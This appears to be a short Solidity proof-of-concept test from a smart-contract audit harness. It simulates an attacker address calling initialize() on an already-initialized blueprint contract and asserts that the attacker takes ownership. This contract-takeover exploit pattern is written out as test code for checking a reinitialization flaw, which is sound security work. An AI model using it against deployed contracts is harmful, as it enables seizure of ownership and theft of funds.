// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attempt to take over the already-initialized blueprint via initialize()
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize reverted: reinitializer(5) already consumed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
